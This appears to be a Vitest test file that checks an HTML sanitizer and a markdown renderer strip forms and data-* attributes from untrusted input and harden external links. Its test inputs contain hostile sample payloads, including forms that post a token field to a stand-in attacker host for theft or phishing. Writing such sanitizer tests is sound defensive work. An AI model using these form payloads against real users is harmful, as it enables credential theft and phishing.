// @vitest-environment jsdom
import { describe, expect, it } from "vitest";

import { renderMarkdownToHtml } from "./markdown";
import { sanitizeHtml, sanitizeHtmlSync } from "./sanitize";

describe("sanitizeHtml and renderMarkdownToHtml", () => {
  it("strips form elements and arbitrary data-* attributes from untrusted HTML", async () => {
    const dirty = [
      '<form action="https://attacker.example/steal" method="POST">',
      '<input name="token" value="x">',
      "<button>Sign in</button>",
      "</form>",
      '<img alt="x" data-repo-image="/other/secret.png" data-mermaid-source="graph TD; A-->B">',
      '<picture><source data-repo-srcset="/other/secret.png"><img alt="p"></picture>'
    ].join("");

    const clean = await sanitizeHtml(dirty, "html");
    expect(clean).not.toContain("<form");
    expect(clean).not.toContain("attacker.example");
    expect(clean).not.toContain("data-repo-image");
    expect(clean).not.toContain("data-repo-srcset");
    expect(clean).not.toContain("data-mermaid-source");

    const cleanSync = sanitizeHtmlSync(dirty, "html");
    expect(cleanSync).not.toBeNull();
    expect(cleanSync).not.toContain("<form");
    expect(cleanSync).not.toContain("data-repo-image");
  });

  it("strips form elements and data-* attributes in renderMarkdownToHtml while keeping GFM task lists and links", () => {
    const md = [
      "- [x] done task",
      "",
      '[Docs](/doc/start) and [External](https://example.com)',
      "",
      '<form action="https://attacker.example/phish"><button>Go</button></form>',
      '<img alt="spoof" data-repo-image="/other/slice/secret.png">'
    ].join("\n");

    const html = renderMarkdownToHtml(md);
    expect(html).toContain('type="checkbox"');
    expect(html).toContain('href="/doc/start"');
    expect(html).toContain('href="https://example.com"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(html).not.toContain("<form");
    expect(html).not.toContain("attacker.example");
    expect(html).not.toContain("data-repo-image");
  });

  it("hardens external SVG links with target=_blank and rel=noopener noreferrer", async () => {
    const svg =
      '<svg xmlns="http://www.w3.org/2000/svg"><a href="https://example.com"><text>Click</text></a></svg>';
    const clean = await sanitizeHtml(svg, "svg");
    expect(clean).toContain('target="_blank"');
    expect(clean).toContain('rel="noopener noreferrer"');
  });
});
